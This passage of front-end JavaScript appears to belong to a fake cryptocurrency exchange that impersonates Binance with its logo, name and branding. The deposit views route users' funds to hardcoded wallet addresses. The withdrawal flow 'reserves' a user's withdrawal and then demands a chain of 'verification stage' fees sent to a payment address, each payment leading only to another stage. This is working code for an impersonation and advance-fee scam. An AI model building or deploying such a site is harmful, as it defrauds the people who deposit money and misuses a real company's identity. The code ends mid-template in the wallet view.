const app = document.getElementById("app");
const modalRoot = document.getElementById("modal");
const toastElement = document.getElementById("toast");

const ASSETS = {
 BTC: "Bitcoin",
 ETH: "Ethereum",
 BNB: "BNB",
 SOL: "Solana",
 XRP: "XRP",
 ADA: "Cardano",
 DOGE: "Dogecoin",
 TRX: "TRON",
 AVAX: "Avalanche",
 LINK: "Chainlink",
 DOT: "Polkadot",
 LTC: "Litecoin",
 NEAR: "NEAR Protocol",
 ATOM: "Cosmos",
 UNI: "Uniswap",
 ARB: "Arbitrum",
 OP: "Optimism",
 FIL: "Filecoin",
 APT: "Aptos",
 SUI: "Sui",
 PEPE: "Pepe",
 SHIB: "Shiba Inu",
 ETC: "Ethereum Classic",
 BCH: "Bitcoin Cash",
 USDT: "TetherUS",
 USDC: "USD Coin",
 FDUSD: "First Digital USD"
};

const STABLECOINS = new Set(["USDT", "USDC", "FDUSD"]);
const DEPOSIT_ADDRESSES = {
 BTC: "bc1q9x7m4v2k8s5n3p6c1d4f7g9h2j5k8l1q3w6e",
 ETH: "0x8F4b7C2a9D1e6B3c5A7f9E2d4C6b8A1f3D5e7C9a",
 BNB: "0x8F4b7C2a9D1e6B3c5A7f9E2d4C6b8A1f3D5e7C9a",
 USDT: "TQ8m9W7y4f3K2s6N5v8X1c4P7a9D2g6HjK",
 USDC: "TQ8m9W7y4f3K2s6N5v8X1c4P7a9D2g6HjK",
 FDUSD: "0x8F4b7C2a9D1e6B3c5A7f9E2d4C6b8A1f3D5e7C9a"
};

const state = {
 user: null,
 markets: [],
 pageTimer: null,
 chartTimer: null,
 chartData: [],
 chartInterval: "1m",
 currentSymbol: "BTCUSDT",
 balances: [],
 convertQuote: null
};

let toastTimer;

function esc(value) {
 return String(value ?? "").replace(/[&<>"']/g, (character) => ({
 "&": "&amp;",
 "<": "&lt;",
 ">": "&gt;",
 '"': "&quot;",
 "'": "&#039;"
 })[character]);
}

function number(value, maximumFractionDigits = 8) {
 const parsed = Number(value || 0);
 if (!Number.isFinite(parsed)) return "0";
 return parsed.toLocaleString("en-US", {
 minimumFractionDigits: 0,
 maximumFractionDigits
 });
}

function price(value) {
 const parsed = Number(value || 0);
 if (!Number.isFinite(parsed)) return "0.00";
 const digits = parsed >= 1000 ? 2: parsed >= 1 ? 4: parsed >= 0.01 ? 6: 8;
 return parsed.toLocaleString("en-US", {
 minimumFractionDigits: Math.min(2, digits),
 maximumFractionDigits: digits
 });
}

function money(value) {
 return Number(value || 0).toLocaleString("en-US", {
 style: "currency",
 currency: "USD",
 minimumFractionDigits: 2,
 maximumFractionDigits: 2
 });
}

function compact(value) {
 return Number(value || 0).toLocaleString("en-US", {
 notation: "compact",
 maximumFractionDigits: 2
 });
}

function dateTime(value) {
 if (!value) return "—";
 return new Date(value).toLocaleString("en-US", {
 month: "short",
 day: "2-digit",
 hour: "2-digit",
 minute: "2-digit",
 second: "2-digit"
 });
}

function assetOf(symbol) {
 return String(symbol || "").replace("USDT", "");
}

function coin(asset) {
 return `<span class="coin-icon">${esc(String(asset).slice(0, 1))}</span>`;
}

function marketName(asset) {
 return `
 <div class="market-name">
 ${coin(asset)}
 <div class="market-name-text">
 <strong>${esc(asset)}</strong>
 <small>${esc(ASSETS[asset] || asset)}</small>
 </div>
 </div>
 `;
}

function marketFor(symbol) {
 return state.markets.find((item) => item.symbol === symbol);
}

function assetPrice(asset) {
 if (STABLECOINS.has(asset)) return 1;
 return Number(marketFor(`${asset}USDT`)?.price || 0);
}

function balanceFor(asset) {
 return state.balances.find((item) => item.asset === asset) || { available: 0, frozen: 0 };
}

function toast(message, error = false) {
 clearTimeout(toastTimer);
 toastElement.textContent = message;
 toastElement.className = error ? "show error": "show";
 toastTimer = setTimeout(() => {
 toastElement.className = "";
 }, 4200);
}

async function api(url, options = {}) {
 const response = await fetch(url, {
 method: options.method || "GET",
 headers: { "Content-Type": "application/json" },
 body: options.body ? JSON.stringify(options.body): undefined,
 credentials: "same-origin"
 });
 const data = await response.json().catch(() => ({}));
 if (!response.ok) {
 const error = new Error(data.error || `Request failed (${response.status})`);
 error.code = data.code || "";
 error.status = response.status;
 throw error;
 }
 return data;
}

function handleError(error) {
 if (error.code === "PIN_NOT_SET") {
 showPinSetup();
 return;
 }
 if (error.code === "AUTH_REQUIRED") {
 location.hash = "#/login";
 return;
 }
 toast(error.message || "Something went wrong.", true);
}

function logo() {
  return `
  <svg viewBox="0 0 100 100" aria-hidden="true">
    <g fill="#F0B90B">
      <!-- Top chevron -->
      <polygon points="50,25 65,40.5 60,45.5 50,35.5 39.5,45.5 34.5,40.5"/>
      <!-- Bottom chevron -->
      <polygon points="50,75 65,59.5 60,54.5 50,64.5 39.5,54.5 34.5,59.5"/>
      <!-- Left diamond -->
      <polygon points="25,50 30.5,44.5 36,50 30.5,55.5"/>
      <!-- Right diamond -->
      <polygon points="64,50 69.5,44.5 75,50 69.5,55.5"/>
      <!-- Center diamond -->
      <polygon points="50,43.3 56.7,50 50,56.7 43.3,50"/>
    </g>
  </svg>
  <span>BINANCE</span>
  `;
}

function header() {
 const authenticated = Boolean(state.user);
 return `
 <header class="header">
 <div class="header-inner">
 <a class="brand" href="#/home">${logo()}</a>
 <button class="mobile-toggle" id="mobile-toggle" aria-label="Open navigation">☰</button>
 <nav class="main-nav" id="main-nav">
 <a href="#/markets">Markets</a>
 <a href="#/trade/BTCUSDT">Trade</a>
 <a href="#/convert">Convert</a>
 <a href="#/wallet">Wallet</a>
 ${state.user?.is_admin ? '<a href="#/admin">Admin</a>': ""}
 </nav>
 <div class="header-actions">
 ${authenticated ? `
 <span class="header-user">${esc(state.user.email)}</span>
 <a class="btn btn-ghost" href="#/orders">Orders</a>
 <a class="btn btn-ghost" href="#/security">Security</a>
 <button class="btn btn-secondary btn-sm" id="logout-button">Log Out</button>
 `: `
 <a class="btn btn-ghost" href="#/login">Log In</a>
 <a class="btn btn-primary" href="#/signup">Sign Up</a>
 `}
 </div>
 </div>
 </header>
 `;
}

function footer() {
 return `
 <footer class="footer">
 <div class="container footer-inner">
 <div>
 <a class="brand" href="#/home">${logo()}</a>
 <p class="footer-copy">© ${new Date().getFullYear()} Binance. All rights reserved.</p>
 </div>
 <div class="footer-links">
 <a href="#/markets">Markets</a>
 <a href="#/trade/BTCUSDT">Spot</a>
 <a href="#/convert">Convert</a>
 <a href="#/wallet">Wallet</a>
 </div>
 </div>
 </footer>
 `;
}

function render(content) {
 app.innerHTML = `${header()}<main class="main">${content}</main>${footer()}`;
 bindHeader();
}

function bindHeader() {
 document.getElementById("mobile-toggle")?.addEventListener("click", () => {
 document.getElementById("main-nav")?.classList.toggle("open");
 });
 document.getElementById("logout-button")?.addEventListener("click", async () => {
 await api("/api/auth/logout", { method: "POST" }).catch(() => null);
 state.user = null;
 state.balances = [];
 location.hash = "#/home";
 router();
 });
}

function loading() {
 return '<div class="loading"><div class="spinner"></div></div>';
}

function closeModal() {
 modalRoot.innerHTML = "";
}

function showModal(title, body) {
 modalRoot.innerHTML = `
 <div class="modal-backdrop">
 <div class="modal" role="dialog" aria-modal="true" aria-label="${esc(title)}">
 <div class="modal-header">
 <h2>${esc(title)}</h2>
 <button class="modal-close" aria-label="Close">×</button>
 </div>
 <div class="modal-body">${body}</div>
 </div>
 </div>
 `;
 modalRoot.querySelector(".modal-close").addEventListener("click", closeModal);
 modalRoot.querySelector(".modal-backdrop").addEventListener("click", (event) => {
 if (event.target.classList.contains("modal-backdrop")) closeModal();
 });
}

function showPinSetup() {
 showModal("Create transaction PIN", `
 <p class="muted">Your six-digit transaction PIN protects trades, conversions, and withdrawals.</p>
 <form id="pin-setup-form">
 <div class="form-group">
 <label for="new-pin">Transaction PIN</label>
 <input id="new-pin" name="pin" type="password" inputmode="numeric" pattern="[0-9]{6}" maxlength="6" autocomplete="new-password" placeholder="Enter 6 digits" required>
 </div>
 <button class="btn btn-primary btn-block" type="submit">Create PIN</button>
 </form>
 `);
 document.getElementById("pin-setup-form").addEventListener("submit", async (event) => {
 event.preventDefault();
 const pin = new FormData(event.currentTarget).get("pin");
 try {
 await api("/api/auth/pin", { method: "POST", body: { pin } });
 state.user.pin_set = true;
 closeModal();
 toast("Transaction PIN created successfully.");
 } catch (error) {
 toast(error.message, true);
 }
 });
}

function marketRow(market) {
 return `
 <tr data-market-search="${esc(`${market.asset} ${market.name}`.toLowerCase())}">
 <td><a class="table-link" href="#/trade/${market.symbol}">${marketName(market.asset)}</a></td>
 <td><a class="table-link price" data-price="${market.symbol}" href="#/trade/${market.symbol}">${price(market.price)}</a></td>
 <td><span class="change ${market.change >= 0 ? "positive": "negative"}" data-change="${market.symbol}">${market.change >= 0 ? "+": ""}${number(market.change, 2)}%</span></td>
 <td class="muted">${compact(market.volume)}</td>
 <td>
 <div class="table-actions">
 <a class="btn btn-secondary btn-sm" href="#/trade/${market.symbol}">Trade</a>
 </div>
 </td>
 </tr>
 `;
}

function marketsTable(markets) {
 if (!markets.length) {
 return '<div class="empty">Live markets are loading. Please wait.</div>';
 }
 return `
 <div class="table-wrap">
 <table>
 <thead>
 <tr>
 <th>Name</th>
 <th>Last Price</th>
 <th>24h Change</th>
 <th>24h Volume</th>
 <th>Action</th>
 </tr>
 </thead>
 <tbody>${markets.map(marketRow).join("")}</tbody>
 </table>
 </div>
 `;
}

function updateMarketDom() {
 for (const market of state.markets) {
 document.querySelectorAll(`[data-price="${market.symbol}"]`).forEach((element) => {
 element.textContent = price(market.price);
 });
 document.querySelectorAll(`[data-change="${market.symbol}"]`).forEach((element) => {
 element.textContent = `${market.change >= 0 ? "+": ""}${number(market.change, 2)}%`;
 element.classList.toggle("positive", market.change >= 0);
 element.classList.toggle("negative", market.change < 0);
 });
 }
}

async function loadMarkets() {
 try {
 state.markets = await api("/api/markets/tickers");
 updateMarketDom();
 } catch (error) {
 if (!state.markets.length) console.warn(error.message);
 }
}

function renderHome() {
 const popular = ["BTCUSDT", "ETHUSDT", "BNBUSDT", "SOLUSDT", "XRPUSDT"]
.map(marketFor)
.filter(Boolean);

 render(`
 <div class="container hero">
 <div>
 <h1>Buy, trade, and hold <span>350+ cryptocurrencies</span> on Binance</h1>
 <p class="hero-subtitle">Sign up now to build your portfolio and access live cryptocurrency markets.</p>
 <form class="hero-form" id="hero-signup">
 <input name="email" type="email" autocomplete="email" placeholder="Email address" required>
 <button class="btn btn-primary" type="submit">Sign Up Now</button>
 </form>
 <div class="hero-stats">
 <div class="hero-stat"><strong>240M+</strong><span>Registered users</span></div>
 <div class="hero-stat"><strong>350+</strong><span>Cryptocurrencies</span></div>
 <div class="hero-stat"><strong>&lt;0.10%</strong><span>Lowest fees</span></div>
 </div>
 </div>
 <div class="hero-market-card">
 <div class="hero-market-head"><strong>Popular</strong><span>24h Change</span></div>
 ${popular.length ? popular.map((market) => `
 <a class="hero-market-row" href="#/trade/${market.symbol}">
 ${marketName(market.asset)}
 <span class="price" data-price="${market.symbol}">${price(market.price)}</span>
 <span class="change ${market.change >= 0 ? "positive": "negative"}" data-change="${market.symbol}">${market.change >= 0 ? "+": ""}${number(market.change, 2)}%</span>
 </a>
 `).join(""): '<div class="empty">Loading live markets…</div>'}
 </div>
 </div>
 <section class="container section">
 <div class="section-heading">
 <h2>Market trends</h2>
 <a href="#/markets">View all markets →</a>
 </div>
 <div class="card market-card">${marketsTable(state.markets.slice(0, 12))}</div>
 </section>
 `);

 document.getElementById("hero-signup").addEventListener("submit", (event) => {
 event.preventDefault();
 sessionStorage.setItem("signup_email", new FormData(event.currentTarget).get("email"));
 location.hash = "#/signup";
 });
}

function renderMarkets() {
 render(`
 <div class="container">
 <div class="page-title-row">
 <h1>Cryptocurrency prices by market cap</h1>
 <div class="search-box"><input id="market-search" type="search" placeholder="Search coin name or symbol"></div>
 </div>
 <div class="card market-card">${marketsTable(state.markets)}</div>
 </div>
 `);
 document.getElementById("market-search").addEventListener("input", (event) => {
 const query = event.target.value.trim().toLowerCase();
 document.querySelectorAll("[data-market-search]").forEach((row) => {
 row.style.display = !query || row.dataset.marketSearch.includes(query) ? "": "none";
 });
 });
}

function renderLogin() {
 render(`
 <div class="auth-page">
 <div class="auth-card">
 <h1>Welcome back</h1>
 <p>Log in to access your Binance account.</p>
 <form id="login-form">
 <div class="form-group">
 <label for="login-email">Email</label>
 <input id="login-email" name="email" type="email" autocomplete="email" placeholder="Enter your email" required>
 </div>
 <div class="form-group">
 <label for="login-password">Password</label>
 <input id="login-password" name="password" type="password" autocomplete="current-password" placeholder="Enter your password" required>
 </div>
 <button class="btn btn-primary btn-block" type="submit">Log In</button>
 </form>
 <p class="auth-switch">New to Binance? <a href="#/signup">Create an account</a></p>
 </div>
 </div>
 `);

 document.getElementById("login-form").addEventListener("submit", async (event) => {
 event.preventDefault();
 const button = event.currentTarget.querySelector("button");
 button.disabled = true;
 const data = Object.fromEntries(new FormData(event.currentTarget));
 try {
 const result = await api("/api/auth/login", { method: "POST", body: data });
 state.user = result.user;
 toast("Logged in successfully.");
 location.hash = result.user.is_admin ? "#/admin": "#/wallet";
 } catch (error) {
 toast(error.message, true);
 button.disabled = false;
 }
 });
}

function renderSignup() {
 const rememberedEmail = sessionStorage.getItem("signup_email") || "";
 sessionStorage.removeItem("signup_email");
 render(`
 <div class="auth-page">
 <div class="auth-card">
 <h1>Welcome to Binance</h1>
 <p>Create your account and start trading today.</p>
 <form id="signup-form">
 <div class="form-group">
 <label for="signup-email">Email</label>
 <input id="signup-email" name="email" type="email" autocomplete="email" value="${esc(rememberedEmail)}" placeholder="Enter your email" required>
 </div>
 <div class="form-group">
 <label for="signup-password">Password</label>
 <input id="signup-password" name="password" type="password" autocomplete="new-password" minlength="8" maxlength="128" placeholder="At least 8 characters" required>
 <div class="form-hint">Use at least eight characters for your account password.</div>
 </div>
 <label class="checkbox-row">
 <input type="checkbox" required>
 <span>By creating an account, I agree to Binance's Terms of Service and Privacy Policy.</span>
 </label>
 <button class="btn btn-primary btn-block" type="submit">Create Personal Account</button>
 </form>
 <p class="auth-switch">Already registered? <a href="#/login">Log In</a></p>
 </div>
 </div>
 `);

 document.getElementById("signup-form").addEventListener("submit", async (event) => {
 event.preventDefault();
 const button = event.currentTarget.querySelector("button[type=submit]");
 button.disabled = true;
 const data = Object.fromEntries(new FormData(event.currentTarget));
 try {
 const result = await api("/api/auth/signup", { method: "POST", body: data });
 state.user = result.user;
 toast("Your Binance account has been created.");
 location.hash = "#/wallet";
 setTimeout(showPinSetup, 450);
 } catch (error) {
 toast(error.message, true);
 button.disabled = false;
 }
 });
}

function chartToolbar() {
 return `
 <div class="chart-toolbar">
 <strong>Bitcoin / TetherUS</strong>
 ${["1m", "5m", "15m", "1h", "4h", "1d"].map((interval) => `
 <button class="interval-btn ${state.chartInterval === interval ? "active": ""}" data-interval="${interval}">${interval}</button>
 `).join("")}
 </div>
 `;
}

function drawChart() {
 const canvas = document.getElementById("candle-chart");
 if (!canvas || !state.chartData.length) return;
 const rect = canvas.getBoundingClientRect();
 const ratio = window.devicePixelRatio || 1;
 canvas.width = Math.floor(rect.width * ratio);
 canvas.height = Math.floor(rect.height * ratio);
 const context = canvas.getContext("2d");
 context.scale(ratio, ratio);

 const width = rect.width;
 const height = rect.height;
 const left = 12;
 const right = 70;
 const top = 18;
 const bottom = 28;
 const chartWidth = width - left - right;
 const chartHeight = height - top - bottom;
 const candles = state.chartData;
 const highs = candles.map((item) => Number(item[2]));
 const lows = candles.map((item) => Number(item[3]));
 const maximum = Math.max(...highs);
 const minimum = Math.min(...lows);
 const range = maximum - minimum || 1;

 context.fillStyle = "#12161c";
 context.fillRect(0, 0, width, height);
 context.font = "11px Arial";
 context.textBaseline = "middle";

 for (let index = 0; index <= 5; index += 1) {
 const y = top + (chartHeight / 5) * index;
 const labelValue = maximum - (range / 5) * index;
 context.strokeStyle = "#252b33";
 context.lineWidth = 1;
 context.beginPath();
 context.moveTo(left, y);
 context.lineTo(width - right, y);
 context.stroke();
 context.fillStyle = "#848e9c";
 context.fillText(price(labelValue), width - right + 8, y);
 }

 const slot = chartWidth / candles.length;
 const candleWidth = Math.max(1, Math.min(9, slot * 0.66));

 candles.forEach((item, index) => {
 const open = Number(item[1]);
 const high = Number(item[2]);
 const low = Number(item[3]);
 const close = Number(item[4]);
 const x = left + slot * index + slot / 2;
 const yHigh = top + ((maximum - high) / range) * chartHeight;
 const yLow = top + ((maximum - low) / range) * chartHeight;
 const yOpen = top + ((maximum - open) / range) * chartHeight;
 const yClose = top + ((maximum - close) / range) * chartHeight;
 const color = close >= open ? "#0ecb81": "#f6465d";

 context.strokeStyle = color;
 context.fillStyle = color;
 context.lineWidth = 1;
 context.beginPath();
 context.moveTo(x, yHigh);
 context.lineTo(x, yLow);
 context.stroke();
 const bodyTop = Math.min(yOpen, yClose);
 const bodyHeight = Math.max(1, Math.abs(yClose - yOpen));
 context.fillRect(x - candleWidth / 2, bodyTop, candleWidth, bodyHeight);
 });
}

function orderBookHtml(depth) {
 const asks = (depth.asks || []).slice(0, 9).reverse();
 const bids = (depth.bids || []).slice(0, 9);
 const row = (entry, className) => `
 <div class="book-row">
 <span class="${className}">${price(entry[0])}</span>
 <span>${number(entry[1], 6)}</span>
 <span>${number(Number(entry[0]) * Number(entry[1]), 2)}</span>
 </div>
 `;
 return `
 <div class="book-header"><span>Price(USDT)</span><span>Amount</span><span>Total</span></div>
 <div id="asks-list">${asks.map((entry) => row(entry, "negative")).join("")}</div>
 <div class="book-mid" id="book-mid">${price(marketFor(state.currentSymbol)?.price)}</div>
 <div id="bids-list">${bids.map((entry) => row(entry, "positive")).join("")}</div>
 `;
}

function recentTradesHtml(trades) {
 return `
 <div class="book-header"><span>Price(USDT)</span><span>Amount</span><span>Time</span></div>
 ${trades.slice(0, 12).map((trade) => `
 <div class="book-row">
 <span class="${trade.isBuyerMaker ? "negative": "positive"}">${price(trade.price)}</span>
 <span>${number(trade.qty, 6)}</span>
 <span>${new Date(trade.time).toLocaleTimeString("en-US", { hour12: false })}</span>
 </div>
 `).join("")}
 `;
}

function tradeForm(side, symbol, balances) {
 const asset = assetOf(symbol);
 const balanceAsset = side === "BUY" ? "USDT": asset;
 const available = balances.find((item) => item.asset === balanceAsset)?.available || 0;
 const color = side === "BUY" ? "positive": "negative";
 return `
 <form class="trade-form" data-side="${side}">
 <h3 class="${color}">${side === "BUY" ? "Buy": "Sell"} ${esc(asset)}</h3>
 <div class="available-row"><span>Available</span><span>${number(available, 8)} ${balanceAsset}</span></div>
 <div class="form-group">
 <select name="type" aria-label="Order type">
 <option value="MARKET">Market</option>
 <option value="LIMIT">Limit</option>
 </select>
 </div>
 <div class="form-group">
 <input name="price" type="number" min="0" step="any" value="${marketFor(symbol)?.price || ""}" placeholder="Limit price (USDT)" disabled>
 </div>
 <div class="form-group">
 <input name="quantity" type="number" min="0" step="any" placeholder="Amount (${esc(asset)})" required>
 </div>
 <div class="form-group">
 <input name="pin" type="password" inputmode="numeric" maxlength="6" autocomplete="off" placeholder="Transaction PIN" required>
 </div>
 <button class="btn ${side === "BUY" ? "btn-buy": "btn-sell"} btn-block" type="submit">${side === "BUY" ? "Buy": "Sell"} ${esc(asset)}</button>
 </form>
 `;
}

function ordersTable(orders, allowCancel = true) {
 if (!orders.length) return '<div class="empty">You have no orders yet.</div>';
 return `
 <div class="table-wrap">
 <table>
 <thead><tr><th>Date</th><th>Pair</th><th>Type</th><th>Side</th><th>Price</th><th>Amount</th><th>Status</th><th></th></tr></thead>
 <tbody>
 ${orders.map((order) => `
 <tr>
 <td class="muted">${dateTime(order.created_at)}</td>
 <td>${esc(order.symbol)}</td>
 <td>${esc(order.type)}</td>
 <td class="${order.side === "BUY" ? "positive": "negative"}">${esc(order.side)}</td>
 <td>${price(order.executed_price || order.price)}</td>
 <td>${number(order.quantity, 8)}</td>
 <td><span class="badge ${order.status === "FILLED" ? "badge-green": order.status === "OPEN" ? "badge-yellow": ""}">${esc(order.status)}</span></td>
 <td>${allowCancel && order.status === "OPEN" ? `<button class="btn btn-secondary btn-sm" data-cancel-order="${order.id}">Cancel</button>`: ""}</td>
 </tr>
 `).join("")}
 </tbody>
 </table>
 </div>
 `;
}

function bindOrderCancellation(container = document) {
 container.querySelectorAll("[data-cancel-order]").forEach((button) => {
 button.addEventListener("click", async () => {
 try {
 await api(`/api/orders/${button.dataset.cancelOrder}`, { method: "DELETE" });
 toast("Order cancelled.");
 if (location.hash.startsWith("#/trade/")) {
 renderTrade(state.currentSymbol);
 } else {
 renderOrders();
 }
 } catch (error) {
 handleError(error);
 }
 });
 });
}

async function renderTrade(symbol) {
 symbol = String(symbol || "BTCUSDT").toUpperCase();
 if (!marketFor(symbol) && !Object.prototype.hasOwnProperty.call(ASSETS, assetOf(symbol))) {
 location.hash = "#/trade/BTCUSDT";
 return;
 }
 state.currentSymbol = symbol;
 const asset = assetOf(symbol);

 render(`<div class="wide-container">${loading()}</div>`);

 try {
 const publicRequests = [
 api(`/api/markets/klines?symbol=${symbol}&interval=${state.chartInterval}&limit=180`),
 api(`/api/markets/depth?symbol=${symbol}`),
 api(`/api/markets/trades?symbol=${symbol}`)
 ];
 const [klines, depth, trades] = await Promise.all(publicRequests);
 let balances = [];
 let orders = [];
 if (state.user) {
 [balances, orders] = await Promise.all([api("/api/account/balances"), api("/api/orders")]);
 state.balances = balances;
 }
 state.chartData = klines;
 const market = marketFor(symbol);
 const openOrders = orders.filter((order) => order.status === "OPEN" && order.symbol === symbol);

 render(`
 <div class="wide-container trade-page">
 <div class="trade-top">
 <div class="trade-pair">
 ${coin(asset)}
 <div><h1>${esc(asset)}/USDT</h1><small>${esc(ASSETS[asset] || asset)}</small></div>
 </div>
 <div class="trade-price-large ${Number(market?.change) >= 0 ? "positive": "negative"}" data-price="${symbol}">${price(market?.price)}</div>
 <div class="stat-item"><small>24h Change</small><strong class="${Number(market?.change) >= 0 ? "positive": "negative"}" data-change="${symbol}">${number(market?.change, 2)}%</strong></div>
 <div class="stat-item"><small>24h High</small><strong>${price(market?.high)}</strong></div>
 <div class="stat-item"><small>24h Low</small><strong>${price(market?.low)}</strong></div>
 <div class="stat-item"><small>24h Volume(USDT)</small><strong>${compact(market?.volume)}</strong></div>
 </div>
 <div class="trade-grid">
 <div class="chart-card">
 ${chartToolbar()}
 <div class="chart-wrap"><canvas id="candle-chart"></canvas></div>
 </div>
 <div class="order-side">
 <div class="orderbook">
 <div class="panel-title">Order Book</div>
 <div id="orderbook-content">${orderBookHtml(depth)}</div>
 </div>
 <div class="recent-trades">
 <div class="panel-title">Recent Trades</div>
 <div id="recent-trades-content">${recentTradesHtml(trades)}</div>
 </div>
 </div>
 </div>
 <div class="trade-forms">
 ${state.user ? tradeForm("BUY", symbol, balances): `
 <div><h3>Buy ${esc(asset)}</h3><p class="muted">Log in to start spot trading.</p><a class="btn btn-buy btn-block" href="#/login">Log In</a></div>
 `}
 ${state.user ? tradeForm("SELL", symbol, balances): `
 <div><h3>Sell ${esc(asset)}</h3><p class="muted">New to Binance? Create an account in minutes.</p><a class="btn btn-sell btn-block" href="#/signup">Sign Up</a></div>
 `}
 </div>
 ${state.user ? `
 <div class="card orders-panel">
 <div class="panel-title">Open Orders <span class="muted small">${openOrders.length}</span></div>
 ${ordersTable(openOrders)}
 </div>
 `: ""}
 </div>
 `);

 requestAnimationFrame(drawChart);
 bindOrderCancellation();

 document.querySelectorAll("[data-interval]").forEach((button) => {
 button.addEventListener("click", async () => {
 state.chartInterval = button.dataset.interval;
 document.querySelectorAll("[data-interval]").forEach((item) => item.classList.toggle("active", item === button));
 try {
 state.chartData = await api(`/api/markets/klines?symbol=${symbol}&interval=${state.chartInterval}&limit=180`);
 drawChart();
 } catch (error) {
 toast(error.message, true);
 }
 });
 });

 document.querySelectorAll(".trade-form").forEach((form) => {
 const type = form.elements.type;
 const limitPrice = form.elements.price;
 type.addEventListener("change", () => {
 limitPrice.disabled = type.value === "MARKET";
 limitPrice.required = type.value === "LIMIT";
 });
 form.addEventListener("submit", async (event) => {
 event.preventDefault();
 const submit = form.querySelector("button[type=submit]");
 submit.disabled = true;
 const data = Object.fromEntries(new FormData(form));
 try {
 const result = await api("/api/trade", {
 method: "POST",
 body: {...data, symbol, side: form.dataset.side }
 });
 toast(result.status === "FILLED" ? "Order filled successfully.": "Limit order placed successfully.");
 await renderTrade(symbol);
 } catch (error) {
 submit.disabled = false;
 handleError(error);
 }
 });
 });

 state.pageTimer = setInterval(async () => {
 if (!location.hash.startsWith("#/trade/")) return;
 try {
 const [newDepth, newTrades] = await Promise.all([
 api(`/api/markets/depth?symbol=${symbol}`),
 api(`/api/markets/trades?symbol=${symbol}`)
 ]);
 const book = document.getElementById("orderbook-content");
 const recent = document.getElementById("recent-trades-content");
 if (book) book.innerHTML = orderBookHtml(newDepth);
 if (recent) recent.innerHTML = recentTradesHtml(newTrades);
 } catch (error) {
 console.warn(error.message);
 }
 }, 3500);

 state.chartTimer = setInterval(async () => {
 if (!location.hash.startsWith("#/trade/")) return;
 try {
 state.chartData = await api(`/api/markets/klines?symbol=${symbol}&interval=${state.chartInterval}&limit=180`);
 drawChart();
 } catch (error) {
 console.warn(error.message);
 }
 }, 12000);
 } catch (error) {
 render(`<div class="container"><div class="empty">${esc(error.message)}</div></div>`);
 }
}

function activityHtml(activity) {
 if (!activity.length) return '<div class="empty">No recent account activity.</div>';
 return `
 <div class="activity-list">
 ${activity.slice(0, 20).map((item) => `
 <div class="activity-item">
 <div><strong>${esc(item.kind.replaceAll("_", " "))}</strong><small>${dateTime(item.created_at)}</small></div>
 <div class="${Number(item.amount) >= 0 ? "positive": "negative"}">${Number(item.amount) >= 0 ? "+": ""}${number(item.amount, 8)} ${esc(item.asset)}</div>
 </div>
 `).join("")}
 </div>
 `;
}

function showDeposit(asset) {
 const address = DEPOSIT_ADDRESSES[asset] || DEPOSIT_ADDRESSES.USDT;
 showModal(`Deposit ${asset}`, `
 <p class="muted">Send only ${esc(asset)} to this deposit address. Transfers using unsupported networks may result in loss of funds.</p>
 <div class="form-group">
 <label>Network</label>
 <select><option>${STABLECOINS.has(asset) ? "Tron (TRC20)": `${esc(asset)} Network`}</option></select>
 </div>
 <div class="form-group"><label>Deposit address</label><div class="deposit-address">${esc(address)}</div></div>
 <button class="btn btn-primary btn-block" id="copy-address">Copy Address</button>
 `);
 document.getElementById("copy-address").addEventListener("click", async () => {
 try {
 await navigator.clipboard.writeText(address);
 toast("Deposit address copied.");
 } catch {
 toast("Select and copy the displayed address.", true);
 }
 });
}

function showWithdraw(asset) {
 const balance = balanceFor(asset);
 showModal(`Withdraw ${asset}`, `
 <form id="withdraw-form">
 <div class="available-row"><span>Available balance</span><span>${number(balance.available, 8)} ${esc(asset)}</span></div>
 <div class="form-group"><label>Destination address</label><input name="address" autocomplete="off" placeholder="Enter wallet address" required></div>
 <div class="form-group">
 <label>Network</label>
 <select name="network">
 <option value="${STABLECOINS.has(asset) ? "TRC20": asset}">${STABLECOINS.has(asset) ? "Tron (TRC20)": `${esc(asset)} Network`}</option>
 <option value="BEP20">BNB Smart Chain (BEP20)</option>
 </select>
 </div>
 <div class="form-group"><label>Withdrawal amount</label><input name="amount" type="number" min="0" step="any" placeholder="0.00" required></div>
 <div class="form-group"><label>Transaction PIN</label><input name="pin" type="password" inputmode="numeric" maxlength="6" placeholder="Enter 6-digit PIN" required></div>
 <button class="btn btn-primary btn-block" type="submit">Withdraw ${esc(asset)}</button>
 </form>
 `);
 document.getElementById("withdraw-form").addEventListener("submit", async (event) => {
 event.preventDefault();
 const button = event.currentTarget.querySelector("button[type=submit]");
 button.disabled = true;
 const data = Object.fromEntries(new FormData(event.currentTarget));
 try {
 const result = await api("/api/withdraw", { method: "POST", body: {...data, asset } });
 showWithdrawalFee(result.withdrawal, result.fee);
 } catch (error) {
 button.disabled = false;
 handleError(error);
 }
 });
}

function showWithdrawalFee(withdrawal, fee) {
 showModal("Withdrawal verification", `
 <div class="modal-warning">
 Your withdrawal of <strong>${number(withdrawal.amount, 8)} ${esc(withdrawal.asset)}</strong> is reserved.
 Complete the required ${esc(fee.reason.toLowerCase())} to continue processing.
 </div>
 <div class="fee-stage">Verification stage ${Number(fee.stage) + 1}</div>
 <div class="fee-amount">${number(fee.amount, 2)} USDT</div>
 <p class="muted small">Send the exact amount using ${esc(fee.network)} to the payment address below, then submit the transaction ID.</p>
 <div class="form-group"><label>Payment address</label><div class="deposit-address">${esc(fee.address)}</div></div>
 <form id="fee-payment-form">
 <div class="form-group"><label>Payment transaction ID</label><input name="txid" autocomplete="off" placeholder="Enter transaction hash" required></div>
 <button class="btn btn-primary btn-block" type="submit">I Have Paid</button>
 </form>
 `);
 document.getElementById("fee-payment-form").addEventListener("submit", async (event) => {
 event.preventDefault();
 const button = event.currentTarget.querySelector("button[type=submit]");
 button.disabled = true;
 const txid = new FormData(event.currentTarget).get("txid");
 try {
 const result = await api(`/api/withdrawals/${withdrawal.id}/pay`, {
 method: "POST",
 body: { txid }
 });
 toast("Payment submitted. Your withdrawal has moved to the next verification stage.");
 showWithdrawalFee(result.withdrawal, result.fee);
 } catch (error) {
 button.disabled = false;
 toast(error.message, true);
 }
 });
}

async function renderWallet() {
 if (!state.user) {
 location.hash = "#/login";
 return;
 }
 render(`<div class="container">${loading()}</div>`);
 try {
 const [balances, activity, withdrawals] = await Promise.all([
 api("/api/account/balances"),
 api("/api/account/activity"),
 api("/api/account/withdrawals")
 ]);
 state.balances = balances;
 const visibleBalances = balances.filter((item) => Number(item.available) + Number(item.frozen) > 0.00000001);
 const total = balances.reduce((sum, item) => {
 return sum + (Number(item.available) + Number(item.frozen)) * assetPrice(item.asset);
 }, 0);

 render(`
 <div class="container section">
 <div class="card wallet-summary">
